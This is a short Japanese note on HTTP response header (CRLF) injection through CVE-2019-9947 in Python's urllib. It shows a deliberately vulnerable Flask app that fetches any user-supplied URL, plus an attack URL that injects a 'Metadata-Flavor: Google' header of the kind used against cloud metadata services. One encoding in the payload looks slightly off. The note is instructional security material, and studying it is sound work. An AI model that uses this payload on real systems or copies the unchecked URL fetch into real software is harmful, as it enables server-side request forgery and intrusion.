# HTTPヘッダインジェクション/HTTP response header injection

最初にHTTP/1.1を挿入する必要があるCRLFインジェクション(CVE-2019-9947)

## 脆弱なソースコード (python3.7.2以下)

```
import urllib.request

from flask import Flask, request

app = Flask(__name__)


@app.route("/query")
def query():
    site = request.args.get('site')
    text = urllib.request.urlopen(site).read()
    return text


@app.route("/")
def hello_world():
    return "/query?site=[your website]"


if __name__ == "__main__":
    app.run(debug=False, host="0.0.0.0", port=80)

```

## 攻撃方法

`http://127.0.0.1:6000/query?site=http://localhost:1234/?q=HTTP/1.1%0d%0dMetadata-Flavor:%20Google%0D%0Afuga%0D%0A`

で

`Metadata-Flavor: Google`ヘッダが設定される

